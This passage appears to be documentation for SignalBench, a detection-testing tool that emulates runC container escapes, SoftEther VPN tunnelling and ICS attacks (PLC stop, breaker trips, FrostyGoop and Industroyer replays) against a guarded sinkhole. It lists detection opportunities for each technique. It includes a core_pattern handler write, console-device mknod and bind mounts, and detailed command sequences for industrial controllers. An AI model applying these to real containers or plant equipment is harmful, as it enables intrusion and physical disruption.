4. Probes masked path accessibility via read/stat operations
5. Attempts writes to exposed paths: core_pattern and modprobe are opened for writing and the value goes to /dev/null, so the kernel's settings never change -- not on a host with `--force`, and not on the host of a privileged container
6. Verifies that the settings are what they were; cleanup removes the symlinks

Commands executed:
```bash
# symlinks: /tmp/signalbench_symlinks_<random>/masked_target_<n> -> the paths of step 2
unshare --mount mount --bind /dev/null /tmp/signalbench_masked_path_<random>/mount_test/null_bind
cat /proc/sys/kernel/core_pattern
sh -c "echo '|/tmp/test_handler %p' > /proc/sys/kernel/core_pattern > /dev/null"   # opened, not written
```

Parameters:
- `output_dir`: Directory for logs and artefacts
- `symlink_base`: Base directory for creating symlinks (default: `/tmp/signalbench_symlinks`)

Detection opportunities:
- Symlink creation targeting /proc paths
- Mount syscalls from containers
- Access attempts to masked container paths
- /proc/sys/kernel/* access patterns
- Container escape telemetry signatures

### T1611.013 - RunC Console Escape

Description:
Executes the CVE-2025-52565 runC console escape pattern. Manipulates /dev/pts entries and attempts to bind mount console devices to escape container isolation.

How it works:
1. Enumerates /dev/pts/* entries
2. Creates symlinks from /dev/pts entries to targets:
   - /dev/console
   - /dev/tty
   - /dev/ptmx
3. Attempts /dev/console bind mount operations
4. Probes console access patterns (read/write tests)
5. Attempts mknod operations for device creation
6. Attempts pty manipulation via ptmx access
7. Complete cleanup removes symlinks and unmounts

Commands executed:
```bash
ls -la /dev/pts/
# symlinks: /tmp/signalbench_console_symlinks_<random>/console_target_<n>, pts_link_<n>
mknod /tmp/signalbench_console_escape_<random>/console_bind c 5 1
unshare --mount mount --bind /dev/console /tmp/signalbench_console_escape_<random>/console_bind
```

Parameters:
- `output_dir`: Directory for logs and artefacts
- `symlink_base`: Base directory for creating symlinks (default: `/tmp/signalbench_console_symlinks`)

Detection opportunities:
- /dev/pts enumeration
- Symlinks to console devices
- Console bind mount attempts
- mknod syscalls for character devices
- PTY manipulation patterns

### T1611.014 - RunC Procfs Escape

Description:
Executes the CVE-2025-52881 runC procfs escape pattern. Manipulates mount propagation and attempts to access writable /proc entries to escape container restrictions.

How it works:
1. Attempts shared mount manipulation (mount --make-shared /proc, --make-rslave /), in a mount namespace of its own
2. Creates symlinks targeting /proc/sys/kernel/* paths
3. Probes procfs write accessibility for kernel parameters:
   - /proc/sys/kernel/hostname
   - /proc/sys/kernel/core_pattern
   - /proc/sys/kernel/panic
   - and modprobe, domainname, shmmax, shmall, panic_on_oops, fs/file-max, net/core/somaxconn
4. Attempts writes to writable /proc entries: the hostname in a UTS namespace of its own, core_pattern and panic opened for writing with the value sent to /dev/null
5. Enumerates sysctl entries via /proc/sys traversal
6. Verifies that the settings are what they were; there is nothing to restore

Commands executed:
```bash
unshare --mount mount --make-shared /proc
ls -la /proc/sys/kernel/
cat /proc/sys/kernel/hostname
unshare --uts sh -c "echo 'signalbench-test' > /proc/sys/kernel/hostname"
sysctl -a
```

Parameters:
- `output_dir`: Directory for logs and artefacts
- `symlink_base`: Base directory for creating symlinks (default: `/tmp/signalbench_procfs_symlinks`)

Detection opportunities:
- Mount propagation changes (make-shared, make-slave)
- /proc/sys/kernel write attempts
- sysctl enumeration from containers
- Kernel parameter modification attempts
- Container escape via procfs signatures

---

## COMMAND AND CONTROL - Protocol Tunneling

### T1572-SOFTETHER - Protocol Tunneling - SoftEther / PacketiX VPN Simulation

**MITRE ATT&CK:** [T1572 -- Protocol Tunneling](https://attack.mitre.org/techniques/T1572/)  
**Threat actor reference:** Unit42 CL-STA-1062 / TinyRCT backdoor (2024) -- adversaries deployed SoftEther VPN as a covert C2 tunnel, routing traffic through the VPN protocol to bypass perimeter controls.

Description:

Simulates three SoftEther VPN (commercially marketed as PacketiX VPN) sessions against the sinkhole on port 992. Each session executes a three-round HTTPS POST handshake using the binary PACK wire format from SoftEther's `src/Mayaqua/Pack.c`: `hello` (version negotiation + random challenge), `login` (hub/username/auth-method), and `getconfig` (tunnel configuration request). All nine POSTs go through one `reqwest` client built once per run, with `Connection: Keep-Alive`, and a 200 ms pause between sessions.

Total traffic: **3 sessions x 3 rounds = 9 HTTPS POST requests** to `https://signalbench-vpn.cn:992/vpnsvc/connect.cgi`, approximately matching the SharePoint exfiltration baseline (~10 requests).

Palo Alto App-ID classifies the bidirectional TLS + HTTP-PACK flow as `softether-vpn` / `PacketiX VPN` (both labels appear in Palo Alto's App-ID database for this protocol).

How it works:

1. Resolves sinkhole IP from `sinkhole.signalbench.sigre.xyz`
2. Builds a `reqwest` HTTPS client with `danger_accept_invalid_certs` and resolves `signalbench-vpn.cn` to the sinkhole -- SNI carries the VPN hostname while traffic routes to the sinkhole, never through a proxy set in the environment
3. For each of 3 sessions, sends 3 binary PACK POST requests:
   - **hello**: client version (`0x00020064`), build (`9737`), client string, random u32 ID, 20-byte random challenge
   - **login**: hub name (`VPN`), username (`vpn`), auth method (`anonymous`)
   - **getconfig**: tunnel configuration request
4. PACK bodies use 4-byte BE element count + typed elements (INT/STR/DATA) as defined in `src/Mayaqua/Pack.c`
5. Reports `PARTIAL` when fewer than nine POSTs were answered and `FAILED` when none was
6. User-Agent matches exact SoftEther string from `src/Cedar/Http.c`: `Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1; .NET CLR 1.1.4322; .NET CLR 2.0.50727)`

Sinkhole requirements:

- Port 992 must be open with TLS enabled (self-signed cert at `/opt/signalbench/softether.crt`)
- The sinkhole handler (`handle_softether_tls` -> `handle_softether_vpn` loop) parses the PACK method field and responds with a matching server PACK
- Generate the sinkhole cert: `openssl req -x509 -newkey rsa:2048 -keyout /opt/signalbench/softether.key -out /opt/signalbench/softether.crt -days 3650 -nodes -subj "/CN=SoftEther VPN Server"`

Parameters:

- `log_file` (default: `/tmp/signalbench_t1572_softether.log`) -- path for connection log
- `timeout` (default: `5`) -- per-request timeout in seconds

Artefacts:

- Connection log at the configured `log_file` path (removed at cleanup)

Detection opportunities:

- **Palo Alto App-ID**: flow on port 992 classified as `softether-vpn` / `PacketiX VPN`
- **IDS**: HTTPS POST to `/vpnsvc/connect.cgi` with 4-byte BE element-count prefix in the binary body
- **Behavioural**: repeated HTTPS connections to port 992 from a non-VPN process; `Content-Type: application/octet-stream` on non-standard HTTPS port
- **TLS inspection**: self-signed certificate on port 992; no SNI matching a known VPN provider

## ATT&CK FOR ICS

There are 37 MITRE ATT&CK for ICS techniques. 11 go over Siemens S7comm and 8 over Modbus/TCP with Schneider's UMAS, each speaking the real protocol as Snap7, TIA Portal, STEP 7, a Modbus master or Unity Pro send it -- byte for byte where a capture shows the client's frame; the exceptions are named below (UMAS START_PLC/STOP_PLC have no public capture, the reservation's first two bytes and the downloaded DB's footer checksum are SignalBench's "SB", and DB99 carries no interface section) -- to the sinkhole. It is a responder, not a controller: it answers as a SIMATIC S7-300 CPU 315-2 PN/DP (6ES7 315-2EH14-0AB0, firmware V3.2.7, protection level 1 with a password configured) would on `s7.signalbench.sigre.xyz:102` and as a Modicon M580 (BME P58 2040, firmware V2.70) on `sinkhole.signalbench.sigre.xyz:502`. They are listed under **MITRE ATT&CK FOR ICS** by `signalbench list`, run by ID (`signalbench run T0888-S7`), by tactic with `--matrix ics` (`signalbench category discovery --matrix ics`) or as a suite (`ics-s7-attack-chain`, `ics-modbus-attack-chain`); `category` and `ALL_CAPS` select them only with `--matrix ics` or `--matrix all`. The other 18 are these. The power grid's: the standard messages of IEC 60870-5-104, IEC 61850 MMS and DNP3, and three simulations of known malware by its published network traffic (Industroyer, Industroyer2, COSMICENERGY). The controllers': the standard commands of EtherNet/IP and PCOM, Modbus discovery and restart, and four published attacks (CyberAv3ngers, FrostyGoop, the one on Forescout's decoy, Poland in December 2025). And the services around them: controllers' web pages, the default logins of an SEL device, TriStation as plain commands and as TRITON sent it. Each of these has its own section below, as have T1110.001-S7, T1071.005-MQTT and T1071.005-IOCONTROL, Enterprise techniques that go through the same guard. Two more suites run them against the sinkhole: `ics-protocol-flows` has the protocols' own commands, ten techniques, and `ics-named-attacks` the malware and the published attacks, nine. The two techniques over TriStation are in neither: it is UDP, which never goes to the sinkhole.

What every ICS technique shares:

- **The ICS target guard decides where they go, and nothing overrides it.** `target_host` may name only the service's sinkhole name (or, under Voltron, the peer of the authenticated dispatch; for T1692.001-TRISTATION and T1692.001-TRITON that peer alone); a literal IP or any other host -- from a parameter or `--config` -- is refused before a byte is sent, `--force` and `ALL_CAPS` change nothing, and there is no fallback address. A name that resolves to a private address is refused too, unless that address is named in `SIGNALBENCH_ICS_LAB_SINKHOLE`: to use a lab sinkhole, point the names at it in `/etc/hosts` and set the variable ([how](#a-lab-sinkhole-for-ics)). Every request is decoded by the guard: reads go out through `send_read`, every write, STOP, start, upload and download through `send_state_change` with its label, logged (`[ICS] state change Download: S7 Job 0x1A Request Download ...`).
- **A dry run sends nothing**: no name resolution, no connection, no file. It names the authorised target and the exchange it would make.
- **Every step is bounded**: `timeout_ms` (default 3000, 100-30000) bounds the connection, each send and each reply; the whole exchange is bounded too. Replies are parsed with every length checked: a hostile or silent device ends the run with an error, never a panic or a hang.
- **A log of the whole exchange**: every frame sent and received, in hex with what it is, and the result, at `log_file` (default `/tmp/signalbench_<id>.log` with the ID lower-cased and `-` and `.` as `_`, e.g. `/tmp/signalbench_t0888_s7.log`, `/tmp/signalbench_t1692_001_modbus.log`), created owner-only through the guarded helper; a log an earlier run kept (`--no-cleanup`) is never overwritten. Cleanup removes it (and T0845-S7's saved block).
- **State changes are put back** (the simulations of malware and of published attacks apart, T1692.001-INDUSTROYER, -INDUSTROYER2, -COSMICENERGY and -FORESCOUT, T0836-FROSTYGOOP, T0858-CYBERAV3NGERS, T0858-POLAND and T1692.001-TRITON: they do what the attacker does, to an emulation that keeps each change for its connection only): a technique that writes, stops or downloads restores what it changed in the same connection (writes the original value back, restarts the CPU, deletes the downloaded block, releases the reservation), where a real attacker would not, and reads it back; if it could not, the result is `[PARTIAL]` and says what was not restored. A change whose own answer is lost (late, malformed or never sent), or answered neither acknowledged nor refused, may still have been applied, so the restore is sent all the same and the result is `[PARTIAL]`; only the device's own refusal counts as one (an S7 error code, a Modbus exception other than 05 Acknowledge -- which means the write was taken, to be carried out later -- or UMAS's FD), so an error-free S7 Ack, userdata or Ack_Data of another function answering a STOP, a request download or an _INSE is treated as lost, not refused (the CPU is restarted, the block deleted). A late answer that arrives afterwards is skipped. A run cut off after a state change went out (the whole exchange's bound) is `[PARTIAL]` too ("the device may be left changed"). Nothing is changed that could not be put back as it was: T0858-S7 and T0816-S7 act only on a CPU in RUN, T0858-MODBUS only on a PLC whose program is seen scanning, and T0843.003-S7 downloads nothing if the CPU already has a DB99. The values written are obviously SignalBench's: "SBIC" (0x53424943), "SB" (0x5342), "S" (0x53), DB99 "SIGNALBENCH T0843 BENIGN DB 99".
- **What a firewall reported**: where a section below says what was seen with the reference script on a Palo Alto firewall (2026-12-24), SignalBench's own traffic went across the same firewall on 2026-12-25 (T1071.005-IOCONTROL's on 2026-12-26) and raised the same alerts, technique by technique; T1692.001-TRISTATION and -TRITON, which go only between two of your hosts, were not part of that run. It is what one firewall said, not a promise.
- **No alert does not mean not seen**: most of these commands are normal ones. Opening a breaker or writing a register is what a control system does all day, and only who sends it, and why, makes it an attack. So a firewall may raise no threat and still name the protocol, often the very command, in its traffic log. Look there too, for a source that has no business sending it. That firewall's App-ID for SignalBench's own connections, one for each connection:

  | Technique | App-ID in the traffic log |
  |-----------|---------------------------|
  | T1692.001-IEC104 | 104asdu-system-control-type100, -type103 |
  | T1692.001-INDUSTROYER | 104asdu-process-control-type45, mms-ics-write; for the proxy, web-browsing |
  | T1692.001-INDUSTROYER2 | 104asdu-process-control-type46 |
  | T1692.001-COSMICENERGY | 104asdu-system-control-type103 |
  | T1692.001-MMS | mms-ics-read |
  | T1692.001-DNP3 | dnp3-read |
  | T1692.001-ENIP | cip-ethernet-ip-run |
  | T1692.001-PCOM, T0858-CYBERAV3NGERS | unknown-tcp: it does not know PCOM |
  | T0846-MODBUS | modbus-read-holding-registers; unknown-tcp for one of its 27 connections |
  | T0816-MODBUS | unknown-tcp, though it raised seven Modbus threats |
  | T0836-FROSTYGOOP | modbus-read-holding-registers, modbus-write-single-register, modbus-write-multiple-registers |
  | T1692.001-FORESCOUT | modbus-read-holding-registers, modbus-write-single-coil, modbus-mei-read-device-id, siemens-s7-status-controller |
  | T0858-POLAND | siemens-s7-stop, vnc-base; "incomplete" for the ports only opened and closed |
  | T1110.001-S7 | siemens-s7-setup-communication |
  | T0888-WEB | web-browsing |
  | T1071.005-MQTT, T1071.005-IOCONTROL | mqtt-disconnect |
  | T1694.001-SEL | ftp, telnet |

  The check-ins are web-browsing there, and what tells them apart is the [URL category](#the-published-names) of the server named. The same goes for the two servers T1692.001-INDUSTROYER names to the proxy: both are sorted as malware.
- **Voltron**: `voltron run -t <ICS ID> -a <attacker>` goes to the sinkhole, as `run` does; `voltron run -t <ICS ID> -a <attacker> -v <victim>` proves an internal IT-to-OT path between two of your own hosts: the victim answers as the sinkhole does (as an S7-300 for S7comm, an M580 for Modbus, an RTU, relay, outstation or proxy for the grid's, a ControlLogix for EtherNet/IP, a Vision for PCOM, three web servers, an SEL-2032 for FTP and Telnet, a broker for MQTT, and for TriStation, which the sinkhole does not answer, a Triconex controller), the attacker runs the technique at it, both report, and the hive says FLOW PROVEN, FLOW PROVEN ON FALLBACK PORT or NOT PROVEN ([the device role](#voltron-the-ics-device-role)). Standalone runs never listen: without a victim dispatch the victim branch does nothing.

| ID | Name | Tactic | What it sends | What it changes (and puts back) |
|----|------|--------|---------------|----------------------------------|
| T0888-S7 | Remote System Information Discovery (S7comm) | discovery | COTP CR, Setup Communication, Read SZL 0x0011 and 0x001C (with follow-ons) | nothing |
| T0888-MODBUS | Remote System Information Discovery (Modbus TCP) | discovery | FC 2B/0E Read Device Identification, FC 11 Report Server ID, UMAS INIT_COMM and READ_ID | nothing |
| T0888-WEB | Remote System Information Discovery (controller web pages) | discovery | GET of 23 pages, a connection for each: 16 of a Rockwell controller, 5 of an SEL device, 2 of a Siemens S7-1200, the product named in the Host header | nothing |
| T0846-MODBUS | Remote System Discovery (Modbus TCP) | discovery | FC 03 of register 0 to units 1 to 254, a new connection every ten; then registers 20000 to 20007 and functions 100 to 107, which do not exist | nothing |
| T0868-S7 | Detect Operating Mode (S7comm) | collection | Read SZL 0x0424 (mode, CPU clock) and 0x0232 index 4 (protection, mode selector) | nothing |
| T0868-MODBUS | Detect Operating Mode (Modbus TCP) | collection | UMAS READ_PLC_INFO; FC 03 of %MW0 three times 600 ms apart (moving: RUN) | nothing |
| T0861-S7 | Point & Tag Identification (S7comm) | collection | List Blocks, List Blocks of Type, Block Information of up to 16 OBs/FBs/FCs/DBs (the summary says when there were more) | nothing |
| T0861-MODBUS | Point & Tag Identification (Modbus TCP) | collection | UMAS INIT_COMM, READ_PROJECT_INFO, READ_MEMORY_BLOCK 0x14; FC 03 %MW0-124, FC 01 %M0-127; one-address reads finding where %MW and %M end | nothing |
| T0801-S7 | Monitor Process State (S7comm) | collection | a 10-item Read Var (DB1.DBW0/DBD4/DBD8/DBD12/DBD16/DBD20, MB100, MW102, T0, C0), `polls` times `interval_ms` apart (against a Voltron peer at most 100 s in all: its device serves for 120 s) | nothing |
| T0801-MODBUS | Monitor Process State (Modbus TCP) | collection | FC 04 %MW0-%MW11 and FC 03 %MW30-%MW34, `polls` times `interval_ms` apart (at most 1500) | nothing |
| T0877-S7 | I/O Image (S7comm) | collection | Read Var IB0-IB15 and QB0-QB15 | nothing |
| T0877-MODBUS | I/O Image (Modbus TCP) | collection | FC 01 coils and FC 02 discrete inputs %M0-%M63 | nothing |
| T0845-S7 | Program Upload (S7comm) | collection | Start Upload `_0800001A`, Upload parts, End Upload | nothing (OB1 saved to `block_file`, default `/tmp/signalbench_t0845_s7_ob1.mc7`) |
| T0836-S7 | Modify Parameter (S7comm) | impair_process_control | Read Var / Write Var DB1.DBD48 | DB1.DBD48 := 0x53424943, read back, the original written back and read back |
| T0836-MODBUS | Modify Parameter (Modbus TCP) | impair_process_control | FC 03, FC 06 %MW32, FC 10 %MW30-31 | the set points := "SB"/"SBIC", read back, the originals written back (FC 10) and read back |
| T0836-FROSTYGOOP | Modify Parameter (FrostyGoop) | impair_process_control | Four Modbus connections to unit 254: FC 03 of 5 registers at 53370 and of 10 at 53760, FC 06 of 0 to 53882, FC 10 of ten registers at 54272 | register 53882 := 0, registers 54272 to 54281 := 1 to 10; nothing put back |
| T1692.001-S7 | Unauthorized Message: Command Message (S7comm) | impair_process_control | Read Var QB0-QB3, one Write Var of Q1.0 (BIT) and QB2 | Q1.0 := 1, QB2 := 0x53, read back, the originals written back and read back |
| T1692.001-MODBUS | Unauthorized Message: Command Message (Modbus TCP) | impair_process_control | FC 01 %M100-108, FC 05 %M100, FC 0F %M101-108 | %M100 := ON, %M101-108 := 0x53, read back, the originals written back (FC 0F) and read back |
| T1692.001-IEC104 | Unauthorized Message: Command Message (IEC 104) | impair_process_control | Three connections: TESTFR, STARTDT and an interrogation of station 65535; STARTDT and a clock synchronisation; STARTDT, an interrogation of station 1, single commands (type 45) for outputs 10 and 34, double commands (type 46) for breaker 1258, the interrogation again | the clock set to this host's; output 10 on and off (select, execute), output 34 on and off, breaker 1258 opened and closed, the last interrogation compared with the first |
| T1692.001-MMS | Unauthorized Message: Command Message (IEC 61850 MMS) | impair_process_control | COTP CR (TSAP 00 01), MMS initiate, getNameList, reads of three switches, a write to each one's `$CO$Pos$Oper` | the three switches opened, read back, ordered back and read back |
| T1692.001-DNP3 | Unauthorized Message: Command Message (DNP3) | impair_process_control | Reads (vendor, all classes), disable unsolicited, write of the restart flag, direct operate, stop application, warm and cold restart, six points and four functions that do not exist, a broadcast, enable unsolicited | breaker 0 tripped, the application stopped and the outstation restarted (which puts both back), unsolicited reports on and off; the binary inputs read at the end |
| T1692.001-INDUSTROYER | Unauthorized Message: Command Message (Industroyer) | impair_process_control | Industroyer's three methods: IEC 104 select and execute of outputs 10 to 15 (2404), MMS writes to three switches (102), and its check-in through a proxy, CONNECT 5.39.218[.]152 and 93.115.27[.]57 as text (3128) | outputs switched, switches opened; nothing put back, as the malware does not |
| T1692.001-INDUSTROYER2 | Unauthorized Message: Command Message (Industroyer2) | impair_process_control | Two IEC 104 connections at once: interrogation, then a double command every 3 s | 16 breakers of station 1 and 8 of station 2 opened; nothing put back |
| T1692.001-COSMICENERGY | Unauthorized Message: Command Message (COSMICENERGY) | impair_process_control | Two IEC 104 connections one after the other: interrogation, eight single commands without a select, clock synchronisation | outputs 34 to 384 switched on, then off; the clock set |
| T1692.001-ENIP | Unauthorized Message: Command Message (EtherNet/IP) | impair_process_control | ListIdentity, RegisterSession, CIP Get Attributes All, Read Tag and Write Tag of `OTLAB_SP`, Stop, Start, Reset | the tag := 1, the controller stopped, started and reset; the tag written back and read back |
| T1692.001-PCOM | Unauthorized Message: Command Message (PCOM) | impair_process_control | ID, UG, the binary request for the name, RW of ten integers, SW, CCS, CCR | integer MI 0 := 1, the controller stopped and started; MI 0 written back and read back |
| T1692.001-FORESCOUT | Unauthorized Message: Command Message (Forescout decoy) | impair_process_control | Modbus: FC 04, FC 2B/0E, FC 03, the units 1 to 254, 100 registers at 1, 10 and 100, FC 05 to coils 200 and 1; S7comm: SZL 0x001C and 0x0424 | coil 200 on, coil 1 off and on; nothing put back |
| T1692.001-TRISTATION | Unauthorized Message: Command Message (TriStation) [VOLTRON-ONLY] | impair_process_control | UDP 1502, only between two SignalBench hosts: connection request, control program status 0x13, attach 0x0D, chassis status 0x18, a download change (0x01, 0x37, 0x0B), status, halt 0x15, run 0x14 | the program halted and run again; the download change (plain text) stays with the victim's made-up controller, which drops it |
| T1692.001-TRITON | Unauthorized Message: Command Message (TRITON) [VOLTRON-ONLY] | impair_process_control | The same datagrams, as TRITON's traffic is known | as above; nothing put back |
| T0858-S7 | Change Operating Mode (S7comm) | execution | SZL 0x0424, PLC STOP (job 0x29), SZL 0x0424, PI P_PROGRAM, SZL 0x0424 | RUN -> STOP -> warm restart -> RUN |
| T0858-MODBUS | Change Operating Mode (Modbus TCP) | execution | UMAS INIT_COMM, TAKE_PLC_RESERVATION, READ_PLC_INFO, %MW0 three times; only if it moves: STOP_PLC (0x41), START_PLC (0x40), each followed by %MW0 three times and KEEP_ALIVE between; RELEASE | RUN -> STOP (the program held) -> RUN; the reservation released |
| T0858-CYBERAV3NGERS | Change Operating Mode (CyberAv3ngers) | execution | PCOM: ID, UG, the name, RW of ten integers, SW, CCS, CCR | integer MI 0 := 1, the controller stopped and started; the integer is not put back |
| T0858-POLAND | Change Operating Mode (Poland 2025) | execution | A connection to each of TCP 102, 502, 11740, 554, 3389, 5900, 80 and 443, closed with nothing sent; then S7comm SZL 0x001C and PLC STOP | RUN -> STOP; not started again |
| T0816-S7 | Device Restart/Shutdown (S7comm) | inhibit_response_function | SZL 0x0424, PLC STOP, PI P_PROGRAM "C " (cold restart), SZL 0x0424, SZL 0x00A0 | RUN -> STOP -> restart -> RUN; the diagnostic buffer read back |
| T0816-MODBUS | Device Restart/Shutdown (Modbus TCP) | inhibit_response_function | FC 2B/0E, FC 11, FC 08/000A clear counters, FC 08/0001 restart communications, FC 05, 06, 0F and 10, registers 20000 to 20007 and functions 100 to 107, FC 08/0004 force listen-only mode | coils 0 to 7 and registers 0 and 1, written back and read back |
| T0843.003-S7 | Program Download: Program Append (S7comm) | lateral_movement | Block Information of DB99 (nothing more if the CPU has one), Request Download `_0A00099P`, the CPU's jobs 0x1B and 0x1C answered, PI _INSE, Block Information, SZL 0x0232; PI _DELE | DB99 added to the running program, then deleted (Block Information 0xD209); the program checksums back where they were, or `[PARTIAL]` |
| T1694.001-SEL | Insecure Credentials: Default Credentials (SEL FTP and Telnet) | lateral_movement | FTP: USER and PASS with two default logins, CWD, RETR of three files, STOR of two, QUIT; Telnet: ACC, CAL, QUIT | nothing: no file goes over |

T1692.001 Command Message is the current ATT&CK for ICS technique for what was T0855 Unauthorized Command Message (T1692 Unauthorized Message, v20.1), and T1694.001 Default Credentials for what was T0812 (T1694 Insecure Credentials). T0843.003 Program Append is the sub-technique of T0843 Program Download for what T0843.003-S7 does: one new block added to a program that keeps running (no STOP, nothing replaced) -- not .001 Download All or .002 Online Edit. Not built: Program Upload over Modbus -- the sinkhole answers UMAS program upload (0x33-0x35) with an FD refusal.

### S7comm (TCP 102)

Each S7 technique opens the session as Snap7's client does: a COTP Connection Request (TPKT `03 00 00 16`, source reference 0x0001, TPDU size 1024, calling TSAP 0x0100 -- a PG -- and called TSAP 0x0102: rack 0, slot 2), then Setup Communication (AmQ 1/1, PDU 480; the CPU agrees 240). PDU references count up from 1, little-endian on the wire as Snap7's and TIA Portal's do. The SZL reads, Read Var, Write Var, PLC STOP, the cold start and upload are Snap7's frames; the warm restart and the download TIA Portal's: request download, then the CPU's own job 0x1B for each part of the block, answered with an Ack_Data carrying it (`1b 00 | <length> 00 fb <bytes>`), its job 0x1C acknowledged, then PI `_INSE`. The guard decodes the PG's Ack_Data to the CPU's jobs (the 0x1B answer carries the block) and PI `_INSE`/`_DELE` as downloads, so they go out only labelled Download. DB99 is SignalBench's own: a header, 32 data bytes and a footer whose checksum is "SB" (0x5342), with no interface section, which the sinkhole accepts and a real PG would not produce. Every S7 technique connects as a PG (called TSAP 0x0102), T0801-S7's HMI-like polling included; an HMI's OP connection would call 0x0202. Fragmented userdata replies (SZL 0x001C, long block lists) are followed to their last fragment. A late Ack_Data to an earlier request is skipped. The connection ends with a FIN.

Example (T0888-S7 against the sinkhole):

```
Remote System Information Discovery (S7comm): s7.signalbench.sigre.xyz:102 (198.51.100.20:102): a 6ES7 315-2EH14-0AB0 (CPU 315-2 PN/DP), firmware V3.2.7, hardware 3, boot loader A32.9.9; station 'SIMATIC 300(1)', module 'CPU 315-2 PN/DP', serial 'S C-E6U582172011', memory card 'MMC 2E95C7D4', 'Original Siemens Equipment'; PDU 240 -- SZL 0x0011 (4 records) and 0x001C (10 records) read
```

### Modbus/TCP and UMAS (TCP 502)

Standard functions go to unit 1 (as a Modbus master addresses them), UMAS to unit 0 (as Unity Pro does); transaction IDs count up from a random start, and every reply's transaction, protocol and unit are checked. Read Device Identification is code 01 (basic objects); UMAS frames are `5a <session key> <function> <data>`, answered `5a <key> fe <data>` or refused `5a <key> fd <code>`. T0858-MODBUS follows Unity Pro's session (U2): INIT_COMM, then TAKE_PLC_RESERVATION (its first two bytes SignalBench's `53 42` "SB" where Unity sent `8c 22`, then the station name SIGNALBENCH), KEEP_ALIVE while the reservation is held, RELEASE at the end -- also when a step in between fails. The reservation is PLC-wide (it shuts other engineering stations out), so the guard labels TAKE and RELEASE as state changes (Reserve). The STOP_PLC/START_PLC bytes (`5a <key> 41|40 ff 00`, after TAKE_PLC_RESERVATION's key) follow public UMAS write-ups: no public capture of a Modicon being stopped exists. A late reply to an earlier transaction is skipped. The sinkhole closes a Modbus connection idle for 2 s, so Modbus polling intervals are at most 1500 ms.

Example (T0858-MODBUS against the sinkhole):

```
Change Operating Mode (Modbus TCP): sinkhole.signalbench.sigre.xyz:502 (198.51.100.20:502): reserved as SIGNALBENCH (key 0xfc; READ_PLC_INFO status 0x8e (reserved), CRCs 42fee10b 55bbfd29); %MW0 1175, 1176, 1177 over 1.2 s: moving (the program is scanning: RUN) -> UMAS STOP_PLC acknowledged -> %MW0 1177, 1177, 1177 over 1.2 s: still (the program is not scanning: STOP) -> UMAS START_PLC acknowledged -> %MW0 1178, 1178, 1179 over 1.2 s: moving (the program is scanning: RUN); reservation released
```

### IEC 60870-5-104 (TCP 2404)

The protocol between a grid's control centre and its substations. T1692.001-IEC104 sends the standard's own messages to the sinkhole, which answers as a remote terminal unit (stations 1 and 2) on `sinkhole.signalbench.sigre.xyz:2404`, each on the connection a control centre or a scanner would use for it:

1. TESTFR and STARTDT, then a general interrogation (type 100) of common address 65535, every station: what a scanner sends to find an RTU.
2. STARTDT and a clock synchronisation (type 103) of station 1 to this host's own time.
3. STARTDT and an interrogation of station 1; single commands (type 45) for output 10, selected and then executed, on and then off, and for output 34, executed directly, on and then off; double commands (type 46) for breaker 1258, off and then on; the interrogation again, whose points must be those of the first, or the result is `[PARTIAL]` and names them. 0.25 s between commands.

Sequence numbers are counted and acknowledged as the standard asks; no STOPDT ends a connection, only its close. A connection that fails does not stop the others: the result then begins with `[PARTIAL]` and names what was not done.

What a defender sees: a general interrogation of address 65535, and commands of types 45, 46 and 103, from a host that is not the control centre. Seen with the reference script on a Palo Alto firewall: 92546 IEC-60870-5-104 Traffic Detection; no alert for the commands.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1692_001_iec104.log`)

### T1692.001-MMS - Unauthorized Message: Command Message (IEC 61850 MMS)

MMS (ISO 9506) is how a control room talks to a substation's protection relays under IEC 61850. ATT&CK for ICS T1692.001 Command Message, Impair Process Control. One connection to the sinkhole, which answers as such a relay on `sinkhole.signalbench.sigre.xyz:102`, 0.2 s between requests:

1. A COTP Connection Request to TSAP 00 01 and the MMS initiate request.
2. getNameList: the relay's domains, then the names in each (52 on the sinkhole's).
3. Read `CSWIn$CF$Pos$ctlModel` and `CSWIn$ST$Pos$stVal` of its three switches, CSWI1 to CSWI3.
4. Write `CSWIn$CO$Pos$Oper` of each: open. The positions read again.
5. Each switch ordered back to where it was, and read once more. If that is not confirmed, the result is `[PARTIAL]` or failed and names the switch.

What a defender sees: a new MMS client on TCP 102, one that lists every name before it writes, and writes to `$CO$Pos$Oper` from a host that is not the control centre. Seen with the reference script on a Palo Alto firewall: 31670 ICCP COTP Connection Attempt and 31671 ICCP Unauthorized COTP Connection Established, for the connection; no alert for the writes themselves, but App-ID mms-ics-write in the traffic log. A connection has one App-ID, and for SignalBench's own it was mms-ics-read.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1692_001_mms.log`)

### T1692.001-DNP3 - Unauthorized Message: Command Message (DNP3)

DNP3 (IEEE 1815) joins control centres to outstations in electricity, water and gas. ATT&CK for ICS T1692.001 Command Message, Impair Process Control. One connection to the sinkhole, which answers as an outstation (address 10; the master is 1) on `sinkhole.signalbench.sigre.xyz:20000`:

1. Read the vendor's name (group 0, variation 252) and all data (classes 1, 2, 3 and 0).
2. Disable unsolicited reports (0x15), write the restart flag (group 80), direct operate (0x05) of point 0 with a trip pulse, stop application (0x12), warm restart (0x0E), cold restart (0x0D). 0.5 s after each of these and of the reads.
3. Six reads of analog inputs that do not exist (200 to 205) and four functions that do not exist (0x70 to 0x73): each must be refused.
4. Disable unsolicited reports, sent to address 65535, every outstation. Nothing answers a broadcast; the next answer says that one came.
5. Enable unsolicited reports (0x14), and six of them read.
6. Unsolicited reports disabled again, and binary inputs 0 to 7 read: the breakers closed, the application running. Each restart puts both back. A run that is stopped, or loses an answer, between the trip and the first restart, or while the reports are enabled, sends a cold restart of its own. If nothing confirms that one, as on a connection that was reset, the result names what was not put back.

What a defender sees: the function codes above from a host that is not a master of the outstation, a request to 65535, and a run of answers that refuse a point or a function. Seen with the reference script on a Palo Alto firewall: 31661 DNP3 Read Request and 31665 DNP3 Miscellaneous Request (the vendor's name), 31664 DNP3 Disable Unsolicited Response, 31660 DNP3 Stop Application, 31663 DNP3 Warm Restart, 31659 DNP3 Cold Restart; no alert for the breaker trip.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
